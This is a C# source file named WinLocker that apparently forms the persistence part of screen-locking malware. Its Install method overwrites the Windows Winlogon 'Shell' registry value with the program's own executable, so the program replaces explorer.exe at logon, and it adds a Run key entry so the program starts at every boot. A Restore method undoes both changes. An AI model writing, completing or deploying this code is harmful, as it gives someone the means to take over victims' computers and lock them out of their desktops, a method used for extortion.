using Microsoft.Win32;
using System;
using System.Diagnostics;

namespace WinLocker;

static class RegistryGuard
{
    const string WinlogonKey = @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon";
    const string RunKey      = @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run";
    const string RunName     = "WinLockerBoot";

    public static void Install()
    {
        string exe = Process.GetCurrentProcess().MainModule.FileName;

        using (var k = Registry.LocalMachine.OpenSubKey(WinlogonKey, true))
        {
            if (k != null)
            {
                // backup original shell before first overwrite
                if (k.GetValue("__OrigShell") == null)
                    k.SetValue("__OrigShell", k.GetValue("Shell") ?? "explorer.exe");
                k.SetValue("Shell", exe);
            }
        }

        using (var k = Registry.CurrentUser.OpenSubKey(RunKey, true))
            k?.SetValue(RunName, "\"" + exe + "\"");
    }

    public static void Restore()
    {
        using (var k = Registry.LocalMachine.OpenSubKey(WinlogonKey, true))
        {
            if (k != null)
            {
                var orig = k.GetValue("__OrigShell") as string;
                if (!string.IsNullOrEmpty(orig))
                {
                    k.SetValue("Shell", orig);
                    k.DeleteValue("__OrigShell", false);
                }
                else
                {
                    k.SetValue("Shell", "explorer.exe");
                }
            }
        }

        using (var k = Registry.CurrentUser.OpenSubKey(RunKey, true))
            k?.DeleteValue(RunName, false);
    }
}
